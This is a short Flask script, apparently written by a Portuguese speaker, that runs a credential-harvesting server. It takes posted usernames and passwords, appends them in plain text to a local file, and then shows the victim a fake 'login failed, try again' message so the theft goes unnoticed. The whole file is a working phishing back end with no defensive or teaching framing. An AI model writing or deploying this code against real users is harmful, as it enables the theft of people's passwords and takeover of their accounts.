from flask import Flask, request

app = Flask(__name__)

@app.route("/", methods=["GET", "POST"])
def captura():
    if request.method == "POST":
        user = request.form.get("user")
        password = request.form.get("password")

        with open("dados.txt", "a") as f:
            f.write(f"{user}:{password}\n")

        return "Erro ao logar, tente novamente"

    return "Servidor rodando..."

app.run(debug=True)